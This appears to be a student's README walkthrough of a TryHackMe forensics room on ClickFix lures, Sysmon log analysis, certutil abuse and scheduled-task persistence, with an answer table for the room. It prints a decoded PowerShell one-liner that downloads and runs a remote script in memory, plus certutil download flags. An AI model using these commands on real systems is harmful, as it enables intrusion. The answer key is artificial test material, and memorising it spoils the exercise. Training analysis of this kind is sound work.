# TryHackMe — Home Made (Day 18)

A walkthrough and reference README documenting the **Living Off the Land** room on TryHackMe (`livingofftheland-aoc2026-c6bd7x4o6`), covering ClickFix social engineering, Sysmon Event Viewer analysis, decoding Base64 PowerShell commands in CyberChef, `certutil` abuse, and scheduled task persistence.

## Room Overview

| Field | Details |
| :--- | :--- |
| **Platform** | TryHackMe |
| **Room Title** | Home Made |
| **Room URL** | `https://tryhackme.com/room/livingofftheland-aoc2026-c6bd7x4o6` |
| **Topic** | Living Off the Land (LOLBins), ClickFix & Sysmon Analysis |
| **Last Captured Progress** | 70% |
| **Source File** | `18th room.docx` |

## Attack Overview (ClickFix)

**ClickFix** uses a fake CAPTCHA with a "paste-and-run" social engineering lure. The user executes the attacker's command via the Windows Run dialog (`Win + R`), running in their own user context (Administrator on `WAREVILLE-DSKTP-007`).

## Investigation Notes

- **Task 3 (Sysmon Event ID 1):**
  - Parent process of `powershell.exe`: `explorer.exe`
  - Decoded Base64 (`UTF-16LE (1200)`) payload via CyberChef:
    ```powershell
    IEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')
    ```
- **Task 4 (Sysmon Event ID 11 — File Create):**
  - `certutil.exe` abused with flags `-urlcache -split -f`
  - File written to disk: `C:\Windows\stage2.exe`
- **Task 5 (Persistence):**
  - Windows utility used for persistence: `schtasks.exe`
  - User context of scheduled task: `SYSTEM`

## Verified Q&A

| Question | Answer |
| :--- | :--- |
| Which process is the parent of `powershell.exe` in the Sysmon log? | `explorer.exe` |
| After decoding the Base64 command, what URL does the script attempt to download from? | `http://179.197.236.7/update.ps1` |
| Which PowerShell command did the attacker use to run the downloaded script directly in memory? | `IEX` |
| What `certutil` flag combination is being abused here to download a file instead of caching a certificate? | `-urlcache -split -f` |
| Where is the file written to disk as a result of the command? | `C:\Windows\stage2.exe` |
| What native Windows utility is used to establish persistence in this stage? | `schtasks.exe` |
| What user context does the scheduled task run as? | `SYSTEM` |

## Recommended Next Rooms

- *Living Off the Land*
- *Living Off the Land Attack*
